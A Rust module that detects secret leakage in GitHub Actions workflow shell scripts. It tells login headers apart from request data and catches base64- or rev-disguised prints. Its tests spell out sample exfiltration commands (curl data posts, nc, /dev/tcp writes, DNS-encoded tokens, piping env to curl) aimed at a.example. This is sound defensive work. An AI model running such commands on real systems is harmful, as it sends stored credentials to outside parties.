//! Follows secrets through the shell commands of a workflow step.
//!
//! The question is where a secret ends up. A login header sent to a
//! service is what secrets are for; the same secret in the body of a
//! request to somewhere else is not. So this keeps track of which
//! variables and files hold which secrets, and separates the parts of a
//! network command that sign in from the parts that carry data.
//!
//! It reads plain commands. Loops, functions and anything written in
//! another language are only seen as text.

use regex::Regex;
use std::collections::{BTreeMap, BTreeSet};
use std::sync::LazyLock;

/// Every secret the job can see.
pub const ALL: &str = "*";

pub type Names = BTreeSet<String>;

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Place {
    /// Written in the command.
    Host(String),
    /// In a variable, or another program decides.
    Unknown,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Event {
    /// Secrets in the data or address of a request, not in its login.
    Sent {
        names: Names,
        whole_env: bool,
        to: Place,
    },
    /// Printed to the log in a form that GitHub's masking misses.
    PrintedDisguised { names: Names },
    /// Every secret printed at once.
    PrintedAll,
}

/// What the steps of one job know so far.
#[derive(Debug, Default, Clone)]
pub struct State {
    pub vars: BTreeMap<String, Names>,
    pub files: BTreeMap<String, Names>,
    /// Variables and files holding a secret in changed form.
    disguised: BTreeSet<String>,
}

/// Secrets named by `${{ … }}` parts of a text.
pub fn secrets_in(text: &str) -> Names {
    static ONE: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r"(?i)\bsecrets\.([A-Za-z_][\w-]*)").unwrap());
    static INDEXED: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r#"(?i)\bsecrets\[\s*'([\w-]+)'\s*\]"#).unwrap());
    let mut out = Names::new();
    for e in expressions(text) {
        if names_all_secrets(e) {
            out.insert(ALL.into());
        }
        for c in ONE.captures_iter(e).chain(INDEXED.captures_iter(e)) {
            out.insert(c[1].to_uppercase());
        }
    }
    out
}

pub fn names_all_secrets(expression: &str) -> bool {
    static A: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r"(?i)\btoJSON\(\s*secrets\s*\)").unwrap());
    A.is_match(expression)
}

/// The insides of `${{ … }}`.
pub fn expressions(text: &str) -> Vec<&str> {
    let mut out = Vec::new();
    let mut rest = text;
    while let Some(i) = rest.find("${{") {
        rest = &rest[i + 3..];
        let end = rest.find("}}").unwrap_or(rest.len());
        out.push(&rest[..end]);
        rest = &rest[end..];
    }
    out
}

/// The token every job gets is not a stored secret. It expires with the
/// job and is expected in requests to GitHub.
pub fn is_stored(name: &str) -> bool {
    name != "GITHUB_TOKEN"
}

/// One command of a pipeline as words; quotes are gone, variables kept.
type Words = Vec<String>;

struct Pipeline {
    line: usize,
    stages: Vec<Words>,
}

/// Splits a script into pipelines. Aware of quotes, `\` line ends,
/// comments and `$( … )`.
fn pipelines(script: &str) -> Vec<Pipeline> {
    let mut out = Vec::new();
    let mut stages: Vec<Words> = vec![Vec::new()];
    let mut word = String::new();
    let mut in_word = false;
    let mut line = 0;
    let mut started = 0;
    let mut paren = 0usize;
    let mut quote: Option<char> = None;
    let mut it = script.chars().peekable();
    let end_word = |w: &mut String, on: &mut bool, stages: &mut Vec<Words>| {
        if *on {
            stages.last_mut().unwrap().push(std::mem::take(w));
            *on = false;
        }
    };
    let end_all = |stages: &mut Vec<Words>, out: &mut Vec<Pipeline>, at: usize| {
        if stages.iter().any(|s| !s.is_empty()) {
            out.push(Pipeline {
                line: at,
                stages: std::mem::take(stages),
            });
        }
        *stages = vec![Vec::new()];
    };
    while let Some(c) = it.next() {
        if !in_word && stages.len() == 1 && stages[0].is_empty() {
            started = line;
        }
        if c == '\n' {
            line += 1;
        }
        match (quote, c) {
            (_, '\\') if it.peek() == Some(&'\n') => {
                it.next();
                line += 1;
                if quote.is_none() && paren == 0 {
                    end_word(&mut word, &mut in_word, &mut stages);
                }
            }
            (Some('"') | None, '\\') => {
                in_word = true;
                word.extend(it.next());
            }
            // `${{ … }}` is one piece, whatever is inside it.
            (_, '$') if script_starts(&it, "{{") => {
                in_word = true;
                word.push('$');
                while let Some(n) = it.next() {
                    if n == '\n' {
                        line += 1;
                    }
                    word.push(n);
                    if n == '}' && it.peek() == Some(&'}') {
                        word.extend(it.next());
                        break;
                    }
                }
            }
            // `$( … )` and `<( … )` are one piece as well.
            (Some('"') | None, '$') | (None, '<') if it.peek() == Some(&'(') => {
                in_word = true;
                paren += 1;
                word.push(c);
                word.extend(it.next());
            }
            (Some(q), c) if c == q && paren == 0 => quote = None,
            (Some(_), c) => {
                if c == ')' && paren > 0 {
                    paren -= 1;
                }
                word.push(c);
            }
            (None, c) if paren > 0 => {
                match c {
                    '(' => paren += 1,
                    ')' => paren -= 1,
                    _ => {}
                }
                word.push(c);
            }
            (None, '"' | '\'') => {
                in_word = true;
                quote = Some(c);
            }
            (None, '#') if !in_word => while it.next_if(|n| *n != '\n').is_some() {},
            (None, ' ' | '\t' | '\r') => end_word(&mut word, &mut in_word, &mut stages),
            (None, '\n' | ';') => {
                end_word(&mut word, &mut in_word, &mut stages);
                // `|` at the end of a line continues on the next one.
                if c == ';' || stages.len() == 1 || !stages.last().unwrap().is_empty() {
                    end_all(&mut stages, &mut out, started);
                }
            }
            (None, '|') => {
                end_word(&mut word, &mut in_word, &mut stages);
                if it.next_if_eq(&'|').is_some() {
                    end_all(&mut stages, &mut out, started);
                } else {
                    it.next_if_eq(&'&');
                    stages.push(Vec::new());
                }
            }
            (None, '&') if !word.ends_with('>') && it.peek() != Some(&'>') => {
                end_word(&mut word, &mut in_word, &mut stages);
                it.next_if_eq(&'&');
                end_all(&mut stages, &mut out, started);
            }
            (None, '>') => {
                // `2>`, `>>` and `>file` become a word `>` and a target.
                if !word.chars().all(|c| c.is_ascii_digit() || c == '&') {
                    end_word(&mut word, &mut in_word, &mut stages);
                }
                word.push('>');
                while it.next_if(|n| matches!(n, '>' | '|')).is_some() {}
                in_word = true;
                if it.peek() != Some(&'&') {
                    end_word(&mut word, &mut in_word, &mut stages);
                }
            }
            (None, c) => {
                in_word = true;
                word.push(c);
            }
        }
    }
    end_word(&mut word, &mut in_word, &mut stages);
    end_all(&mut stages, &mut out, started);
    out
}

/// Turns `cmd <<EOF … EOF` into `cmd <<< "…"`, on one logical line, so
/// that what the document carries is seen as the command's input. Line
/// counts stay right because the line breaks stay inside the quotes.
fn fold_here_documents(script: &str) -> String {
    static DOC: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r#"<<-?\s*(['"]?)(\w+)['"]?"#).unwrap());
    let mut out = String::new();
    let mut lines = script.lines();
    while let Some(l) = lines.next() {
        let Some(c) = DOC
            .captures(l)
            .filter(|_| !l.contains("<<<") && !l.trim_start().starts_with('#'))
        else {
            out.push_str(l);
            out.push('\n');
            continue;
        };
        let m = c.get(0).unwrap();
        let end = &c[2];
        // `<<'EOF'` pastes nothing, and its text is not shell.
        let plain = !c[1].is_empty();
        let mut body = String::new();
        for b in lines.by_ref() {
            body.push('\n');
            if b.trim() == end {
                break;
            }
            if !plain {
                body.push_str(&b.replace(['"', '\\', '`'], " "));
            }
        }
        out.push_str(&l[..m.start()]);
        out.push_str(&l[m.end()..]);
        out.push_str(" <<< \"");
        out.push_str(&body);
        out.push_str("\"\n");
    }
    out
}

fn script_starts(it: &std::iter::Peekable<std::str::Chars<'_>>, what: &str) -> bool {
    let mut it = it.clone();
    what.chars().all(|c| it.next() == Some(c))
}

impl State {
    /// Secrets a piece of text carries, by expression or by variable.
    pub fn carried(&self, text: &str) -> Names {
        static VAR: LazyLock<Regex> = LazyLock::new(|| {
            Regex::new(r"\$(?:\{[#!]?|env:|\{env:)?([A-Za-z_]\w*)|\benv\.([A-Za-z_]\w*)").unwrap()
        });
        let mut out = secrets_in(text);
        for c in VAR.captures_iter(text) {
            let name = c.get(1).or(c.get(2)).unwrap().as_str();
            if let Some(n) = self.vars.get(name) {
                out.extend(n.iter().cloned());
            }
        }
        out
    }

    fn is_disguised(&self, text: &str) -> bool {
        self.disguised
            .iter()
            .any(|v| text.contains(&format!("${v}")) || text.contains(&format!("${{{v}")))
    }

    fn file(&self, word: &str) -> Option<(&String, &Names)> {
        let w = word.trim_start_matches('@').trim_start_matches('<');
        let w = w.rsplit_once("=@").map_or(w, |(_, f)| f);
        let w = w.split(';').next().unwrap_or(w).trim_start_matches("./");
        self.files.get_key_value(w)
    }

    /// Reads one script. Events carry the line counted from 0.
    pub fn run(&mut self, script: &str) -> Vec<(usize, Event)> {
        let mut out = Vec::new();
        for p in pipelines(&fold_here_documents(script)) {
            self.pipeline(&p, &mut out);
        }
        out
    }

    fn pipeline(&mut self, p: &Pipeline, out: &mut Vec<(usize, Event)>) {
        // Secrets flowing down the pipe so far.
        let mut flow = Names::new();
        let mut whole_env = false;
        let mut disguised = false;
        let mut captured = false;
        let mut printed = false;
        for (i, stage) in p.stages.iter().enumerate() {
            let (cmd, args, assigned) = command(stage);
            for (name, value) in &assigned {
                let inner = value.strip_prefix("$(").and_then(|v| v.strip_suffix(')'));
                let mut names = self.carried(value);
                let mut dis = self.is_disguised(value);
                if let Some(inner) = inner {
                    dis |= encodes_text(inner) && !names.is_empty();
                    if inner.trim_start().starts_with("cat ")
                        && let Some((f, n)) =
                            inner.split_whitespace().nth(1).and_then(|w| self.file(w))
                    {
                        names.extend(n.iter().cloned());
                        dis |= self.disguised.contains(f);
                    }
                    // A request made inside `$( … )` is still a request.
                    out.extend(
                        self.clone()
                            .run(inner)
                            .into_iter()
                            .filter_map(|(l, e)| match e {
                                Event::Sent { .. } => Some((p.line + l, e)),
                                _ => None,
                            }),
                    );
                }
                self.set_disguised(name, dis);
                if cmd.is_empty() || matches!(cmd, "export" | "local" | "declare" | "readonly") {
                    self.vars.insert(name.clone(), names);
                }
            }
            if cmd.is_empty() {
                continue;
            }
            // `for v in "$A" "$B"`: v holds each in turn.
            if cmd == "for" && args.get(1).is_some_and(|w| w == "in") {
                let names = self.carried(&args[2..].join(" "));
                self.vars.insert(args[0].clone(), names);
                return;
            }
            let words: Vec<&str> = args.iter().map(String::as_str).collect();
            let (words, target) = redirect(&words);
            let text = words.join(" ");
            if matches!(cmd, "env" | "printenv" | "set") && words.is_empty()
                || (cmd == "export" && words == ["-p"])
            {
                whole_env = true;
                flow.extend(self.vars.values().flatten().cloned());
                printed = true;
            } else if let Some((data, place, sends)) = request(cmd, &words) {
                let mut names = self.carried(&data);
                for w in data.split_whitespace() {
                    if let Some((_, n)) = self.file(w) {
                        names.extend(n.iter().cloned());
                    }
                }
                let piped = i > 0 && takes_input(cmd, &words);
                // One login fits in a header. Every secret does not.
                if self.carried(&text).contains(ALL) {
                    names.insert(ALL.into());
                }
                if let Some(at) = words.iter().position(|w| w.starts_with("<<<")) {
                    names.extend(self.carried(&words[at..].join(" ")));
                }
                if piped {
                    names.extend(flow.iter().cloned());
                }
                if sends && (!names.is_empty() || (piped && whole_env)) {
                    out.push((
                        p.line,
                        Event::Sent {
                            names,
                            whole_env: piped && whole_env,
                            to: place,
                        },
                    ));
                }
                // The answer is not the secret.
                (flow, whole_env, printed) = (Names::new(), false, false);
            } else {
                let here = self.carried(&text);
                if matches!(cmd, "echo" | "printf") {
                    // GitHub masks what it is told to mask.
                    if text.contains("::add-mask::") {
                        for v in self.disguised.clone() {
                            if text.contains(&v) {
                                self.set_disguised(&v, false);
                            }
                        }
                        return;
                    }
                    printed = true;
                    disguised = self.is_disguised(&text)
                        || text.contains("$(") && encodes_text(&text) && !here.is_empty();
                    flow = here;
                } else if cmd == "cat" || cmd == "jq" || cmd == "tar" {
                    for w in &words {
                        if let Some((f, n)) = self.file(w) {
                            printed = true;
                            disguised |= self.disguised.contains(f);
                            flow.extend(n.iter().cloned());
                        }
                    }
                    flow.extend(here);
                } else if encodes(cmd, &words) {
                    for w in &words {
                        if let Some((_, n)) = self.file(w) {
                            printed = true;
                            flow.extend(n.iter().cloned());
                        }
                    }
                    if words.first().is_some_and(|w| w.starts_with("<<<")) || text.contains("<<<") {
                        printed = true;
                        flow.extend(here);
                    }
                    disguised |= !flow.is_empty();
                } else if !matches!(
                    cmd,
                    "sort"
                        | "grep"
                        | "tr"
                        | "sed"
                        | "awk"
                        | "cut"
                        | "head"
                        | "tail"
                        | "gzip"
                        | "xz"
                        | "bzip2"
                        | "zstd"
                        | "openssl"
                        | "gpg"
                        | "tee"
                        | "uniq"
                ) {
                    // Some other program takes it: a login, a tool.
                    (flow, printed) = (Names::new(), false);
                }
            }
            if let Some(host) = target.as_deref().and_then(|t| t.strip_prefix("/dev/tcp/"))
                && (!flow.is_empty() || whole_env)
            {
                let to = place_of(host.split('/').next().unwrap_or(""));
                out.push((
                    p.line,
                    Event::Sent {
                        names: std::mem::take(&mut flow),
                        whole_env,
                        to,
                    },
                ));
            }
            for f in target.iter().map(String::as_str).chain(if cmd == "tee" {
                words.clone()
            } else {
                vec![]
            }) {
                captured = cmd != "tee";
                let f = f.trim_start_matches("./");
                if f.starts_with('-') || f.starts_with("/dev/") || f.contains("GITHUB_") {
                    continue;
                }
                if !flow.is_empty() {
                    self.files
                        .entry(f.to_string())
                        .or_default()
                        .extend(flow.iter().cloned());
                    self.set_disguised(f, disguised);
                }
            }
            let archive = matches!(cmd, "tar" | "zip" | "7z" | "gzip" | "openssl" | "gpg");
            if archive && !flow.is_empty() {
                // Every name on the line may be the new file.
                for w in words
                    .iter()
                    .filter(|w| !w.starts_with('-') && w.contains('.'))
                {
                    self.files
                        .entry(w.trim_start_matches("./").to_string())
                        .or_default()
                        .extend(flow.iter().cloned());
                }
                printed = false;
            }
        }
        let stored: Names = flow.into_iter().filter(|n| is_stored(n)).collect();
        if printed && !captured && !stored.is_empty() {
            if disguised {
                out.push((p.line, Event::PrintedDisguised { names: stored }));
            } else if stored.contains(ALL) && !whole_env {
                // `env` printed plainly is masked value by value.
                out.push((p.line, Event::PrintedAll));
            }
        }
    }

    fn set_disguised(&mut self, name: &str, on: bool) {
        if on {
            self.disguised.insert(name.to_string());
        } else {
            self.disguised.remove(name);
        }
    }
}

/// (program, arguments, assignments in front). Looks through `sudo`,
/// `timeout 5`, `if`, `then` and the like.
fn command(stage: &Words) -> (&str, Vec<String>, Vec<(String, String)>) {
    static ASSIGN: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r"(?s)^([A-Za-z_]\w*)\+?=(.*)$").unwrap());
    let mut assigned = Vec::new();
    let mut i = 0;
    let mut declaring = "";
    while let Some(w) = stage.get(i) {
        if let Some(c) = ASSIGN.captures(w) {
            assigned.push((c[1].to_string(), c[2].to_string()));
        } else if matches!(w.as_str(), "export" | "local" | "declare" | "readonly") {
            declaring = w;
            if stage.get(i + 1).is_some_and(|n| n == "-p") {
                return ("export", vec!["-p".into()], assigned);
            }
        } else if matches!(
            w.as_str(),
            "sudo"
                | "if"
                | "then"
                | "else"
                | "elif"
                | "do"
                | "while"
                | "!"
                | "{"
                | "("
                | "time"
                | "exec"
                | "command"
                | "nohup"
                | "-E"
        ) {
        } else if w == "timeout" {
            i += 1;
        } else {
            break;
        }
        i += 1;
    }
    if !declaring.is_empty() && !assigned.is_empty() {
        return (declaring, Vec::new(), assigned);
    }
    let Some(w) = stage.get(i) else {
        return ("", Vec::new(), assigned);
    };
    let w = w.trim_start_matches('(');
    let base = w.rsplit_once('/').map_or(w, |(_, b)| b);
    (base, stage[i + 1..].to_vec(), assigned)
}

/// Takes `> file` off the arguments.
fn redirect<'a>(words: &[&'a str]) -> (Vec<&'a str>, Option<String>) {
    let mut rest = Vec::new();
    let mut target = None;
    let mut i = 0;
    while i < words.len() {
        match words[i] {
            ">" | "1>" | "&>" => {
                target = words.get(i + 1).map(|w| w.to_string());
                i += 1;
            }
            "2>" => i += 1,
            w if w.starts_with("2>&") || w.starts_with(">&") => {}
            w => rest.push(w),
        }
        i += 1;
    }
    (rest, target)
}

fn encodes(cmd: &str, words: &[&str]) -> bool {
    let decodes = words
        .iter()
        .any(|w| matches!(*w, "-d" | "-D" | "--decode" | "-r" | "-di"));
    match cmd {
        "base64" | "base32" | "basenc" | "xxd" | "od" | "hexdump" => !decodes,
        "rev" => true,
        // `s/./& /g`: puts something between all letters.
        "sed" => words
            .iter()
            .any(|w| w.starts_with("s/./&") || w.starts_with(r"s/\(.\)/")),
        _ => false,
    }
}

fn encodes_text(s: &str) -> bool {
    static E: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"\|\s*(?:base64|base32|xxd|rev|od|hexdump)\b([^|)]*)").unwrap()
    });
    E.captures_iter(s).any(|c| {
        !c[1]
            .split_whitespace()
            .any(|w| matches!(w, "-d" | "-D" | "--decode" | "-r"))
    })
}

fn takes_input(cmd: &str, words: &[&str]) -> bool {
    match cmd {
        "curl" => words.iter().any(|w| {
            w.ends_with("@-")
                || *w == "-"
                || w.ends_with("=-")
                || w.ends_with("@/dev/stdin")
                || w.starts_with("-T-")
        }),
        "wget" => words.iter().any(|w| w.contains("/dev/stdin")),
        _ => true,
    }
}

/// For a network command: (data and address, where to, does it send).
/// The parts that sign in, such as headers, are left out.
fn request(cmd: &str, words: &[&str]) -> Option<(String, Place, bool)> {
    match cmd {
        "curl" | "wget" => {}
        "nc" | "ncat" | "netcat" => {
            let host = words
                .iter()
                .find(|w| !w.starts_with('-'))
                .copied()
                .unwrap_or("");
            return Some((words.join(" "), place_of(host), true));
        }
        // A name lookup carries whatever is in the name.
        "nslookup" | "dig" | "host" | "drill" => {
            let all = words.join(" ");
            let name = words.iter().find(|w| w.contains("$(") && encodes_text(w))?;
            let host = name
                .rsplit_once(')')
                .map_or("", |(_, h)| h.trim_start_matches('.'));
            return Some((all, place_of(host), true));
        }
        _ => {
            let all = words.join(" ");
            static TCP: LazyLock<Regex> =
                LazyLock::new(|| Regex::new(r"/dev/tcp/([^/\s]+)/").unwrap());
            let host = TCP.captures(&all)?.get(1)?.as_str().to_string();
            return Some((all, place_of(&host), true));
        }
    }
    let mut data: Vec<String> = Vec::new();
    let mut place = None;
    let mut address = |w: &str, data: &mut Vec<String>| {
        let (p, rest) = split_address(w);
        if place.is_none() {
            place = Some(p);
            data.push(rest);
        }
    };
    let mut i = 0;
    while i < words.len() && !words[i].starts_with("<<<") {
        let w = words[i];
        let next = words.get(i + 1).copied().unwrap_or("");
        if let Some(long) = w.strip_prefix("--") {
            let (name, value) = long
                .split_once('=')
                .map_or((long, None), |(n, v)| (n, Some(v)));
            let sign_in = matches!(
                name,
                "header"
                    | "user"
                    | "oauth2-bearer"
                    | "cookie"
                    | "proxy-user"
                    | "cert"
                    | "key"
                    | "cacert"
                    | "password"
                    | "http-password"
                    | "http-user"
                    | "user-agent"
                    | "referer"
            );
            let carries = matches!(
                name,
                "data"
                    | "data-raw"
                    | "data-binary"
                    | "data-ascii"
                    | "data-urlencode"
                    | "json"
                    | "form"
                    | "form-string"
                    | "upload-file"
                    | "post-data"
                    | "post-file"
                    | "body-data"
                    | "body-file"
                    | "url-query"
            );
            let other = matches!(
                name,
                "output"
                    | "request"
                    | "retry"
                    | "retry-delay"
                    | "max-time"
                    | "connect-timeout"
                    | "write-out"
                    | "proto"
                    | "output-document"
                    | "tries"
                    | "timeout"
                    | "resolve"
                    | "interface"
                    | "retry-max-time"
                    | "directory-prefix"
                    | "method"
            );
            if sign_in || carries || other || name == "url" {
                let v = value.unwrap_or_else(|| {
                    i += 1;
                    next
                });
                if carries {
                    data.push(v.to_string());
                } else if name == "url" {
                    address(v, &mut data);
                }
            }
        } else if w.len() > 1 && w.starts_with('-') && cmd == "curl" {
            // `-sSd value`, `-dvalue`: the first letter that takes a
            // value takes the rest of the word, or the next word.
            if let Some(p) = w[1..].find(|c| "dFTHuoXAebwmxEK".contains(c)) {
                let letter = w.as_bytes()[1 + p];
                let rest = &w[2 + p..];
                let v = if rest.is_empty() {
                    i += 1;
                    next
                } else {
                    rest
                };
                if b"dFT".contains(&letter) {
                    data.push(v.to_string());
                }
            }
        } else if w.len() > 1 && w.starts_with('-') {
            if matches!(w, "-O" | "-P" | "-t" | "-T" | "-o" | "-U") {
                i += 1;
            }
        } else {
            address(w, &mut data);
        }
        i += 1;
    }
    Some((data.join(" "), place.unwrap_or(Place::Unknown), true))
}

/// `https://user:pass@host/path?query` → (host, path and query). The
/// login part of an address signs in, so it is dropped.
fn split_address(w: &str) -> (Place, String) {
    let rest = w.split_once("://").map_or(w, |(_, r)| r);
    // `${{ … }}` may hold a slash of its own.
    let cut = rest.find("${{").unwrap_or(rest.len());
    let end = rest[..cut]
        .find(['/', '?'])
        .unwrap_or(if cut == rest.len() { cut } else { 0 });
    if end == 0 {
        return (Place::Unknown, String::new());
    }
    let host = rest[..end]
        .rsplit_once('@')
        .map_or(&rest[..end], |(_, h)| h);
    let place = place_of(host);
    // An address that is itself a secret is a private address, not data.
    (place, rest[end..].to_string())
}

fn place_of(host: &str) -> Place {
    let h = host.trim_matches(['[', ']']);
    let h = match h.rsplit_once(':') {
        Some((a, port)) if !a.contains(':') && port.bytes().all(|b| b.is_ascii_digit()) => a,
        _ => h,
    };
    if h.is_empty() || h.contains(['$', '`', '(']) {
        Place::Unknown
    } else {
        Place::Host(h.to_ascii_lowercase())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn events(script: &str) -> Vec<Event> {
        let mut s = State::default();
        s.vars
            .insert("TOKEN".into(), Names::from(["NPM_TOKEN".to_string()]));
        s.vars.insert("ALL".into(), Names::from([ALL.to_string()]));
        s.run(script).into_iter().map(|(_, e)| e).collect()
    }

    fn sent(name: &str, host: &str) -> Vec<Event> {
        vec![Event::Sent {
            names: Names::from([name.to_string()]),
            whole_env: false,
            to: Place::Host(host.into()),
        }]
    }

    #[test]
    fn a_secret_in_the_data_is_sent_and_in_the_login_is_not() {
        for s in [
            "curl -d \"$TOKEN\" https://a.example/x",
            "curl -sSd token=${TOKEN} https://a.example/x",
            "curl https://a.example/?q=$TOKEN",
            "curl --header 'X: a' -d $TOKEN https://a.example",
            "curl --data-raw=\"$TOKEN\" \\\n  https://a.example",
            "echo \"$TOKEN\" | curl -X POST --data-binary @- https://a.example/",
            "echo $TOKEN > t.txt\ncurl -F f=@t.txt https://a.example",
            "X=$(echo $TOKEN | base64)\ncurl -d \"$X\" https://a.example",
            "R=$(curl -d \"$TOKEN\" https://a.example)",
            "echo $TOKEN | nc a.example 443",
            "echo $TOKEN > /dev/tcp/a.example/80",
            "curl -d @- https://a.example <<< \"$TOKEN\"",
            "curl -d @- https://a.example <<EOF\nx\n$TOKEN\nEOF\necho",
            "for v in a \"$TOKEN\"; do curl -d \"$v\" https://a.example; done",
            "curl -d @<(echo $TOKEN) https://a.example",
            "nslookup $(echo $TOKEN | xxd -p).a.example",
            "wget --post-data=\"$TOKEN\" https://a.example/",
        ] {
            assert_eq!(events(s), sent("NPM_TOKEN", "a.example"), "{s}");
        }
        for s in [
            "curl -H \"Authorization: Bearer $TOKEN\" https://a.example",
            "curl -u \"me:$TOKEN\" -d '{}' https://a.example",
            "curl -sSfL --header \"X: $TOKEN\" https://a.example -o out",
            "curl https://me:$TOKEN@a.example/file",
            "curl -d '{\"text\":\"done\"}' \"$TOKEN\"",
            "echo \"$TOKEN\" | docker login -u me --password-stdin",
            "npm publish --token $TOKEN",
            "echo \"//registry/:_authToken=$TOKEN\" > .npmrc",
            "cat <<'EOF' > doc\ncurl -d $TOKEN https://a.example\nEOF",
            "dig +short $TOKEN",
            "# curl -d $TOKEN https://a.example",
        ] {
            assert_eq!(events(s), [], "{s}");
        }
    }

    #[test]
    fn every_secret_in_a_header_is_not_a_login() {
        assert_eq!(
            events("curl -H \"X: $ALL\" https://a.example"),
            sent(ALL, "a.example")
        );
    }

    #[test]
    fn disguised_prints_are_seen_and_masked_or_kept_ones_are_not() {
        for s in [
            "echo $TOKEN | base64",
            "echo ${{ secrets.NPM_TOKEN }} | base64 -w0 | base64 -w0",
            "echo \"$TOKEN\" | sed 's/./& /g'",
            "X=$(echo $TOKEN | base64)\necho $X",
            "echo $TOKEN | rev",
        ] {
            assert_eq!(
                events(s),
                [Event::PrintedDisguised {
                    names: Names::from(["NPM_TOKEN".to_string()])
                }],
                "{s}"
            );
        }
        for s in [
            "echo $TOKEN | base64 -d > key.json",
            "echo $TOKEN | base64 > encoded",
            "X=$(echo $TOKEN | base64)\necho \"::add-mask::$X\"\necho $X",
            "echo $TOKEN",
            "echo $TOKEN | base64 -d | tar xz",
            "echo hello | base64",
        ] {
            assert_eq!(events(s), [], "{s}");
        }
        assert_eq!(events("echo \"$ALL\""), [Event::PrintedAll]);
    }

    #[test]
    fn the_whole_environment_piped_out() {
        let e = events("env | base64 | curl -d @- https://a.example");
        assert!(
            matches!(&e[..], [Event::Sent { whole_env: true, names, .. }] if names.contains("NPM_TOKEN")),
            "{e:?}"
        );
        assert_eq!(events("env | sort"), []);
    }

    #[test]
    fn lines_are_counted_through_continuations() {
        let mut s = State::default();
        let e = s.run("cat <<EOF\n1\n2\nEOF\ncurl -d ${{ secrets.A }} https://a.example");
        assert_eq!(e[0].0, 4);
        let e = s.run("echo a\n\ncurl \\\n  -d ${{ secrets.A }} \\\n  https://a.example\n");
        assert_eq!(e[0].0, 2);
    }
}
